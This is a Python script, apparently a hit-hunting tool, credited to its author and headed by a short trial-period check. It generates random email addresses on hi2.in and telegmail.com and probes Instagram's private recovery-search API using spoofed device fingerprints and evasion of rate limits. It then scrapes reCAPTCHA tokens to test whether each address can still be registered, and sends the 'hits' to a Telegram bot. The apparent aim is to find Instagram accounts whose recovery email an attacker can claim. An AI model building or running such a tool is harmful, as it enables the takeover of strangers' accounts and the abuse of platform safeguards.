# -*- coding: utf-8 -*-
# ⚡ XAVIER - Hi2 + Telegmail Checker ⚡
# Original Y6SHERA Logic + Xavier UI
# Credits: @x1vierr
import sys
import urllib.request
from datetime import datetime, timezone, timedelta
from email.utils import parsedate_to_datetime

# IST timezone (UTC+05:30)
IST = timezone(timedelta(hours=5, minutes=30))

# Trial window: 21 Dec 2026 00:00:00 se 23 Dec 2026 23:59:59 tak
START_DATE = datetime(2026, 12, 21, 0, 0, 0, tzinfo=IST)
END_DATE = datetime(2026, 12, 23, 23, 59, 59, tzinfo=IST)

def get_online_time():
    """Real online time lata hai taaki device date change karke bypass na ho."""
    urls = ["https://www.google.com", "https://www.cloudflare.com"]
    for url in urls:
        try:
            req = urllib.request.Request(url, method="HEAD")
            with urllib.request.urlopen(req, timeout=5) as resp:
                date_header = resp.headers.get("Date")
                if date_header:
                    return parsedate_to_datetime(date_header).astimezone(IST)
        except Exception:
            continue
    return None

def check_trial():
    now = get_online_time()
    if now is None:
        print("Trial verify karne ke liye internet connection zaroori hai.")
        sys.exit(1)

    if now < START_DATE:
        print("Trial abhi start nahi hua hai (Valid: 21 Dec - 23 Dec 2026).")
        sys.exit(1)

    if now > END_DATE:
        print("Trial expire ho chuka hai (23 Dec 2026 ko khatam).")
        sys.exit(1)

    remaining = END_DATE - now
    print(f"Trial active hai! Bacha hua time: {remaining.days}d {remaining.seconds // 3600}h")

if __name__ == "__main__":
    check_trial()
    # Apna main code iske neeche likho
    print("Script chal rahi hai...")


import sys
import os
import time
import random
import json
import re
import requests
import threading
import uuid
import secrets
import base64
from threading import Lock, local
from datetime import datetime
from requests.adapters import HTTPAdapter

# ═════════════════════════════════════════════════════════════════
#  XAVIER UI COLORS
# ═════════════════════════════════════════════════════════════════
RESET   = '\x1b[0m'
BOLD    = '\x1b[1m'
XAVIER  = '\x1b[1;38;5;51m'     # Electric Cyan
PURPLE  = '\x1b[1;38;5;135m'    # Royal Purple
GOLD    = '\x1b[1;38;5;220m'    # Gold
WHITE   = '\x1b[1;37m'
DIM     = '\x1b[2;37m'
RED     = '\x1b[1;31m'
GREEN   = '\x1b[1;32m'
YELLOW  = '\x1b[1;33m'

THREADS      = 120
req_timeout  = 10
pool_size    = 40
thread_local = local()

OWNER = "@x1vierr"

# ═════════════════════════════════════════════════════════════════
#  BANNER
# ═════════════════════════════════════════════════════════════════
def clear():
    os.system('cls' if os.name == 'nt' else 'clear')

def banner():
    clear()
    print(XAVIER + "═" * 70 + RESET)
    try:
        from cfonts import render
        print(render('XAVIER', font='block', colors=['cyan', 'white'], align='center'))
    except Exception:
        print(XAVIER + "     X A V I E R     " + RESET)
    print(XAVIER + "═" * 70 + RESET)
    print(f"{PURPLE}   ⚡ XAVIER HIT HUNTER ⚡   {DIM}| Hi2 + Telegmail Engine{RESET}")
    print(f"{GOLD}   👑 Credits : {OWNER}{RESET}")
    print(XAVIER + "═" * 70 + RESET)

banner()

chat_id   = input(f"  {GOLD}▸{RESET} {WHITE}Telegram Chat ID   :{RESET} ").strip()
print("")
bot_token = input(f"  {GOLD}▸{RESET} {WHITE}Telegram Bot Token :{RESET} ").strip()
print("")

banner()
print(f"{GREEN}⚡ Starting XAVIER Engine...{RESET}")
print(f"{DIM}   Threads: {THREADS} | Domains: hi2.in + telegmail.com{RESET}")
time.sleep(1.5)

# ═════════════════════════════════════════════════════════════════
#  GLOBALS / STATS 
# ═════════════════════════════════════════════════════════════════
start_time = time.time()
hits  = 0
goods = 0
taken = 0
bad   = 0
_display_lock = Lock()
_file_lock    = Lock()

def display():
    with _display_lock:
        uptime = int(time.time() - start_time)
        h, m, s = uptime // 3600, (uptime % 3600) // 60, uptime % 60
        sys.stdout.write(
            f"\r{XAVIER}[XAVIER]{RESET} "
            f"{DIM}│{RESET} {GREEN}HITS {hits:>4}{RESET} "
            f"{DIM}│{RESET} {XAVIER}GOOD {goods:>4}{RESET} "
            f"{DIM}│{RESET} {YELLOW}TAKEN {taken:>4}{RESET} "
            f"{DIM}│{RESET} {RED}BAD {bad:>4}{RESET} "
            f"{DIM}│{RESET} ⏱  {h:02d}:{m:02d}:{s:02d}   "
        )
        sys.stdout.flush()

def live_display_loop():
    while True:
        display()
        time.sleep(0.5)

# ═════════════════════════════════════════════════════════════════
#  REPORT MANAGER (Xavier UI)
# ═════════════════════════════════════════════════════════════════
class ReportManager:
    def __init__(self, token, chat_id):
        self.token = token
        self.chat_id = chat_id
        self._working = True

    def _send_retry(self, msg, retries=3, delay=1):
        url = f"https://api.telegram.org/bot{self.token}/sendMessage"
        payload = {"chat_id": self.chat_id, "text": msg, "parse_mode": "HTML"}
        for _ in range(retries):
            try:
                r = requests.post(url, json=payload, timeout=8)
                if r.status_code == 200:
                    return True
                time.sleep(delay)
            except Exception:
                time.sleep(delay)
        return False

    def send(self, msg):
        if not self._working:
            return False
        if not self._send_retry(msg):
            self._working = False
            return False
        return True

    def save_file(self, msg, filename='xavier_hits.txt'):
        with _file_lock:
            with open(filename, 'a', encoding='utf-8') as f:
                f.write(f'{msg}\n')

    @staticmethod
    def _esc(s):
        return str(s).replace('&', '&amp;').replace('<', '&lt;').replace('>', '&gt;')

    def format_hit(self, email):
        e = self._esc
        user   = email.split('@')[0]
        domain = email.split('@')[1]
        link   = f"https://instagram.com/{user}/"

        W = 60
        def row(label, value, vcolor=WHITE):
            txt = f"  {label:<11}: {value}"
            pad = W - len(txt)
            if pad < 0: pad = 0
            return (f"{GOLD}  ║{RESET} {WHITE}{label:<11}{RESET}: "
                    f"{vcolor}{value}{RESET}{' ' * pad}{GOLD}║{RESET}")

        console_lines = [
            "",
            f"{GOLD}  ╔{'═' * W}╗{RESET}",
            f"{GOLD}  ║{RESET}  {GREEN}{BOLD}✦  XAVIER — HI2 / TELEMAIL HIT  ✦{RESET}"
            f"{' ' * (W - 30)}{GOLD}║{RESET}",
            f"{GOLD}  ╠{'═' * W}╣{RESET}",
            row("EMAIL",    email,        GREEN),
            row("USERNAME", user,         XAVIER),
            row("DOMAIN",   "@" + domain, XAVIER),
            f"{GOLD}  ╠{'═' * W}╣{RESET}",
            f"{GOLD}  ║{RESET}  {WHITE}IG STATUS  {RESET}: {GREEN}● Found (Exists){RESET}"
            f"{' ' * (W - 27)}{GOLD}║{RESET}",
            f"{GOLD}  ║{RESET}  {WHITE}AVAILABILITY{RESET}: {GREEN}● Available (Not Taken){RESET}"
            f"{' ' * (W - 34)}{GOLD}║{RESET}",
            f"{GOLD}  ╠{'═' * W}╣{RESET}",
            f"{GOLD}  ║{RESET}  {PURPLE}ENGINE  {RESET}: {WHITE}Hi2 & Telegmail Super Engine{RESET}"
            f"{' ' * (W - 35)}{GOLD}║{RESET}",
            f"{GOLD}  ╠{'═' * W}╣{RESET}",
            f"{GOLD}  ║{RESET}  {GOLD}CREDITS {RESET}: {WHITE}@x1vierr{RESET}"
            f"{' ' * (W - 15)}{GOLD}║{RESET}",
            f"{GOLD}  ╚{'═' * W}╝{RESET}",
            "",
        ]
        console_msg = '\n'.join(console_lines)

        tg_lines = [
            "╔═══════════════════════════════╗",
            "   <b>XAVIER — HI2 HIT CAPTURED</b>",
            "╚═══════════════════════════════╝",
            "",
            f"<b>Email</b>      : <code>{e(email)}</code>",
            f"<b>Username</b>   : <b>{e(user)}</b>",
            f"<b>Domain</b>     : @{e(domain)}",
            f"<b>Link</b>       : {e(link)}",
            "",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━",
            "<b>IG Status</b>    : ✅ Found (Exists)",
            "<b>Availability</b> : ✅ Available (Not Taken)",
            "━━━━━━━━━━━━━━━━━━━━━━━━━━",
            "👑 <b>Credits</b> : @x1vierr",
        ]
        return console_msg, '\n'.join(tg_lines)

reporter = ReportManager(bot_token, chat_id)

# ═════════════════════════════════════════════════════════════════
#  CORE API (exact original)
# ═════════════════════════════════════════════════════════════════
BLOKS_VERSION = "5e47baf35c5a270b44c8906c8b99063564b30ef69779f3dee0b828bee2e4ef5b"
IG_URL = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
IG_FIELDS = ('"user_id"','"pk"','"username"','"full_name"',
             '"profile_pic_url"','"is_private"','"is_verified"',
             '"follower_count"','"account_type"')
BK_CONTEXT       = json.dumps({"bloks_version": BLOKS_VERSION, "styles_id": "instagram"})
IG_APP_ID        = '567067343352427'
IG_FRIENDLY_NAME = 'IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/'
IG_LOCALE        = 'en_IN'
IG_ACCEPT_LANG   = 'en-IN, en-US'
EXP_GROUP        = 'caa_iteration_v3_perf_ig_4'
FLOW_VERSION     = 'pre_mt_behavior'
LOGIN_HOME       = 'login_home'
LOGGED_OUT       = 'logged_out'
SEARCH_TYPE      = 'email_or_username'
BUILD_TYPE       = 'release'
QPL_MARKER_ID    = 36707139

RC_SITEKEY     = "6LfEUPkgAAAAAKTgbMoewQkWBEQhO2VPL4QviKct"
RC_CO          = "aHR0cHM6Ly9oaTIuaW46NDQz"
RC_VERSION     = "XrIDux0s7SoNe6_IHkjGC92W"
RC_ANCHOR_URL  = "https://www.google.com/recaptcha/api2/anchor?ar=1"
RC_ENT_ANCHOR  = "https://www.google.com/recaptcha/enterprise/anchor?"
RC_RELOAD_URL  = "https://www.google.com/recaptcha/enterprise/reload"
HI2_API        = "https://hi2.in/api/custom"
USER_AGENT     = "Mozilla/5.0"
AUTH_HEADER    = "Basic bnVsbA=="
ACCEPT_HDR     = "application/json, text/plain, */*"
ALREADY_TAKEN  = "already taken"
RC_TOKEN_SPLIT = "recaptcha-token\" value=\""
RC_RESP_SPLIT  = "resp\",\""

BRANDS = ["samsung", "Google", "Xiaomi", "OnePlus", "Nothing", "OPPO", "vivo", "realme", "motorola", "Apple"]
MODELS = ["SM-G973F", "Pixel 7", "M2102J20SG", "ONEPLUS A6003", "SM-S901B", "iPhone 13", "iPhone 14", "iPhone 15"]
DPIS = ["320", "420", "480", "640"]
RESOLUTIONS = ["720x1280", "1080x1920", "1080x2340", "1080x2400"]
ANDROID_VERS = ["11", "12", "13", "14"]
IG_VERS      = [300, 310, 320, 330, 340]
TZ_OFFSETS   = [0, 120, 180, 240, 300, 330, 360, 420, 480]

EMAIL_CHARS = 'abcdefghijklmnopqrstuvwxyz'
NAME_MIN    = 5
NAME_MAX    = 6
DOMAINS     = ["@hi2.in", "@telegmail.com"]

def get_session(proxy=None):
    key = proxy or "_noproxy_"
    store = getattr(thread_local, "sessions", None)
    if store is None:
        store = {}
        thread_local.sessions = store
    s = store.get(key)
    if s is None:
        s = requests.Session()
        adapter = HTTPAdapter(pool_connections=pool_size, pool_maxsize=pool_size,
                              max_retries=0, pool_block=False)
        s.mount("https://", adapter)
        s.mount("http://", adapter)
        s.headers.update({"Connection": "keep-alive"})
        store[key] = s
    return s

def solve_recaptcha():
    try:
        anchor = f"{RC_ANCHOR_URL}&k={RC_SITEKEY}&co={RC_CO}&hl=en&v={RC_VERSION}&size=invisible"
        params = anchor.split('?')[1]
        r = requests.get(f'{RC_ENT_ANCHOR}{params}', timeout=6)
        tok = r.text.split(RC_TOKEN_SPLIT)[1].split('"')[0]
        payload = f"v={RC_VERSION}&reason=q&c={tok}&k={RC_SITEKEY}&co={RC_CO}&hl=en&size=invisible"
        hdrs = {
            "User-Agent": USER_AGENT,
            "Referer": f"{RC_ENT_ANCHOR}{params}",
            "Content-Type": "application/x-www-form-urlencoded"
        }
        resp = requests.post(RC_RELOAD_URL, data=payload, headers=hdrs, timeout=6)
        return resp.text.split(RC_RESP_SPLIT)[1].split('"')[0]
    except Exception:
        return None

def hi2_is_taken(email):
    if "@" not in email:
        return None
    dom = email.split("@")[1]
    pfx = email.split("@")[0]
    solve = solve_recaptcha()
    if not solve:
        return None
    data = {'domain': dom, 'prefix': pfx, 'recaptcha': solve}
    hdrs = {
        'User-Agent': USER_AGENT,
        'Accept': ACCEPT_HDR,
        'authorization': AUTH_HEADER,
    }
    try:
        r = requests.post(HI2_API, data=data, headers=hdrs, timeout=8)
        res = r.json()
        if ALREADY_TAKEN in str(res):
            return True
        return False
    except Exception:
        return None

def ig_lookup(email):
    dev = str(uuid.uuid4())
    fam = str(uuid.uuid4())
    aid = "android-" + secrets.token_hex(8)
    brd = random.choice(BRANDS)
    mdl = random.choice(MODELS)
    dpi = random.choice(DPIS)
    res = random.choice(RESOLUTIONS)
    av  = random.choice(ANDROID_VERS)
    igv = random.choice(IG_VERS)
    tz  = str(random.choice(TZ_OFFSETS))
    ua  = f"Instagram {igv}.0.0.{random.randint(10,99)} Android ({av}; {dpi}dpi; {res}; {brd}; {mdl}; en_US)"

    inner = {
        "aac": json.dumps({
            "aac_init_timestamp": int(time.time()),
            "aacjid": str(uuid.uuid4()),
            "aaccs": secrets.token_urlsafe(32)
        }),
        "flash_call_permissions_status": {
            "READ_PHONE_STATE": "PERMANENTLY_DENIED",
            "READ_CALL_LOG": "DENIED",
            "ANSWER_PHONE_CALLS": "DENIED"
        },
        "was_headers_prefill_available": 0,
        "network_bssid": None,
        "sfdid": "",
        "fetched_email_token_list": {},
        "search_query": email,
        "auth_secure_device_id": "",
        "ig_oauth_token": [],
        "cloud_trust_token": None,
        "was_headers_prefill_used": 0,
        "sso_accounts_auth_data": [],
        "encrypted_msisdn": "",
        "device_network_info": None,
        "text_input_id": f"akyuf0:{random.randint(50, 70)}",
        "zero_balance_state": None,
        "android_build_type": BUILD_TYPE,
        "accounts_list": [],
        "is_oauth_without_permission": 0,
        "ig_android_qe_device_id": dev,
        "gms_incoming_call_retriever_eligibility": "client_not_supported",
        "search_screen_type": SEARCH_TYPE,
        "is_whatsapp_installed": 1,
        "lois_settings": {"lois_token": ""},
        "ig_vetted_device_nonce": None,
        "headers_infra_flow_id": "",
        "fetched_email_list": []
    }

    outer = {
        "event_request_id": str(uuid.uuid4()),
        "is_from_logged_out": 0,
        "layered_homepage_experiment_group": None,
        "device_id": aid,
        "login_surface": LOGIN_HOME,
        "waterfall_id": str(uuid.uuid4()),
        "INTERNAL__latency_qpl_instance_id": random.uniform(6.3e13, 6.5e13),
        "is_platform_login": 0,
        "context_data": "",
        "login_entry_point": LOGGED_OUT,
        "INTERNAL__latency_qpl_marker_id": QPL_MARKER_ID,
        "family_device_id": fam,
        "offline_experiment_group": EXP_GROUP,
        "access_flow_version": FLOW_VERSION,
        "is_from_logged_in_switcher": 0,
        "qe_device_id": dev
    }

    payload = {
        'params': json.dumps({"client_input_params": inner, "server_params": outer}),
        'bk_client_context': BK_CONTEXT,
        'bloks_versioning_id': BLOKS_VERSION
    }

    hdrs = {
        'User-Agent': ua,
        'accept-language': IG_ACCEPT_LANG,
        'x-bloks-version-id': BLOKS_VERSION,
        'x-fb-friendly-name': IG_FRIENDLY_NAME,
        'x-ig-android-id': aid,
        'x-ig-app-id': IG_APP_ID,
        'x-ig-app-locale': IG_LOCALE,
        'x-ig-device-id': dev,
        'x-ig-family-device-id': fam,
        'x-ig-timezone-offset': tz,
        'x-mid': base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()),
        'x-pigeon-session-id': f'UFS-{uuid.uuid4()}-0',
        'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'
    }

    try:
        r = get_session().post(IG_URL, data=payload, headers=hdrs, timeout=req_timeout)
        code = r.status_code
        if code == 429:
            return (False, 'rate')
        if code in (403, 400):
            tl = r.text.lower()
            if 'checkpoint' in tl or 'rate' in tl:
                return (False, 'rate')
            return (False, 'bad')
        if code != 200:
            return (False, 'bad')

        text = r.text
        low  = text.lower()

        if 'checkpoint_required' in low or 'please wait' in low:
            return (False, 'rate')

        hp = any(k in low for k in IG_FIELDS)
        hq = email.lower() in low

        if hp and hq:
            return (True, 'hit')
        if hq and len(text) > 2000:
            return (True, 'hit')
        return (False, 'bad')
    except Exception:
        return (False, 'err')

def gen_email(dom):
    n = random.randint(NAME_MIN, NAME_MAX)
    return ''.join(random.choices(EMAIL_CHARS, k=n)) + dom

# ═════════════════════════════════════════════════════════════════
#  WORKER (exact original logic)
# ═════════════════════════════════════════════════════════════════
def worker():
    global hits, goods, taken, bad
    while True:
        try:
            email = gen_email(random.choice(DOMAINS))
            ok, st = ig_lookup(email)

            if ok:
                goods += 1
                hi2_taken = None
                try:
                    hi2_taken = hi2_is_taken(email)
                except Exception:
                    hi2_taken = None

                if hi2_taken is False:
                    hits += 1
                    console_msg, tg_msg = reporter.format_hit(email)
                    sys.stdout.write('\r' + ' ' * 140 + '\r')
                    print(console_msg)
                    plain = re.sub(r'<[^>]+>', '', tg_msg)
                    reporter.save_file(plain)
                    reporter.send(tg_msg)
                else:
                    taken += 1
            else:
                bad += 1
                if st == 'rate':
                    time.sleep(0.01)
                elif st == 'err':
                    time.sleep(0.005)
        except Exception:
            time.sleep(0.02)

# ═════════════════════════════════════════════════════════════════
#  MAIN
# ═════════════════════════════════════════════════════════════════
def main():
    threading.Thread(target=live_display_loop, daemon=True).start()
    for _ in range(THREADS):
        threading.Thread(target=worker, daemon=True).start()
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        sys.stdout.write('\x1b[?25h')
        sys.stdout.flush()
        print('\n')
        print(f"{GOLD}  ╔══════════════════════════════════════════════════╗{RESET}")
        print(f"{GOLD}  ║{RESET}   {XAVIER}◄  XAVIER ENGINE — ENDED  ►{RESET}                  {GOLD}║{RESET}")
        print(f"{GOLD}  ╚══════════════════════════════════════════════════╝{RESET}")
        print(f"{DIM}        owner {RESET}{XAVIER}{OWNER}{RESET} {DIM}• made it final{RESET}")
        print()

if __name__ == "__main__":
    main()
